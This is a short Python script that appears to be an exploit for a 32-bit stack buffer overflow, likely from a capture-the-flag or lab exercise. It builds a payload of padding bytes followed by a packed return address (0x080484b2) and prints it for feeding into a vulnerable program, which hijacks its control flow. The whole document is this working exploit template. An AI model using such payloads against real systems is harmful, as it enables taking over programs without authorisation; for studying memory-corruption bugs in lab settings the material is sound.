from struct import pack

ret_addr = 0x080484b2

output = "A" * 10
output += "BBBB"
output += "CCCC"
output += pack("<I", ret_addr)

print(output)
